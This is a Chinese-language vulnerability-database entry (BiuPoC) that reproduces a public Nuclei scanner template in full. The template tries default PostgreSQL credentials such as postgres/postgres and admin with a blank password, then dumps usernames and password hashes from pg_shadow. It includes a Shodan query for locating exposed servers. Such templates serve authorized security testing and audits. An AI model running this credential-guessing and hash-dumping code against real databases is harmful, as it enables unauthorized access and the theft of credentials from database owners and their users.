---
title: 'pgsql-list-password-hashes: PostgreSQL List Password Hashes'
cve: ''
severity: 高危
type: ''
vendor: postgresql
product: PostgreSQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-list-password-hashes.yaml
biupoc_url: https://poc.biu.life/ti/yj9fm1GfNykzfdFgK_E6FPsJhrRLkNo9_vUZ0HVccarb5C6dAjPafxJaTZq4HtpE4kldpOVAfpRUYWsmz19dbfjAORVNU7iyiDA
references:
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9636
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/postgresql/pgsql-list-password-hashes.yaml
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://www.postgresql.org/docs/current/auth-password.html
- https://dba.stackexchange.com/questions/317731/how-to-get-a-users-password-in-postgresql
- https://stackoverflow.com/questions/32766442/get-encrypted-password-for-postgresql-login-role
---

# pgsql-list-password-hashes: PostgreSQL List Password Hashes

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yj9fm1GfNykzfdFgK_E6FPsJhrRLkNo9_vUZ0HVccarb5C6dAjPafxJaTZq4HtpE4kldpOVAfpRUYWsmz19dbfjAORVNU7iyiDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PostgreSQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dump password hashes in use within a PostgreSQL database.

## PoC

```yaml
id: pgsql-list-password-hashes

info:
  name: PostgreSQL List Password Hashes
  author: pussycat0x
  severity: high
  description: |
    Dump password hashes in use within a PostgreSQL database.
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md#postgresql-list-password-hashes
    - https://launchbylunch.com/posts/2024/Jan/16/postgres-password-encryption/#postgresql-password-encryption-scram-sha-256
    - https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/auxiliary/scanner/postgres/postgres_hashdump.md
  metadata:
    verified: true
    max-request: 8
    shodan-query: "product:\"PostgreSQL\""
  tags: js,network,postgresql,authenticated,enum,discovery
javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      const postgres = require('nuclei/postgres');
      const client = new postgres.PGClient;
      connected =  client.ExecuteQuery(Host, Port, User, Pass, Db, "SELECT usename, passwd FROM pg_shadow");
      Export(connected)

    args:
      Host: "{{Host}}"
      Port: 5432
      User: "{{usernames}}"
      Pass: "{{password}}"
      Db: "{{database}}"

    payloads:
      usernames:
        - postgres
        - admin
      password:
        - postgres
        -
        - 123
        - amber
      database:
        - postgres

    attack: clusterbomb

    extractors:
      - type: json
        json:
          - '.Rows[] | "\(.usename) : \(.passwd)"'
# digest: 490a0046304402202dca4b438160b93abae5b76b5df5814c8a5aaa0a08396805476f49f98129b58702200d25dfdce66ebd2238d71a7756bf8320c97780b93b94cb63a52430105b541f22:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pgsql-list-password-hashes-postgresql-list-password-hashes.yaml`](../../pocs/2025/2025_pgsql-list-password-hashes-postgresql-list-password-hashes.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-list-password-hashes.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/projectdiscovery/nuclei-templates/issues/9636
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/postgresql/pgsql-list-password-hashes.yaml
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://www.postgresql.org/docs/current/auth-password.html
- https://dba.stackexchange.com/questions/317731/how-to-get-a-users-password-in-postgresql
- https://stackoverflow.com/questions/32766442/get-encrypted-password-for-postgresql-login-role
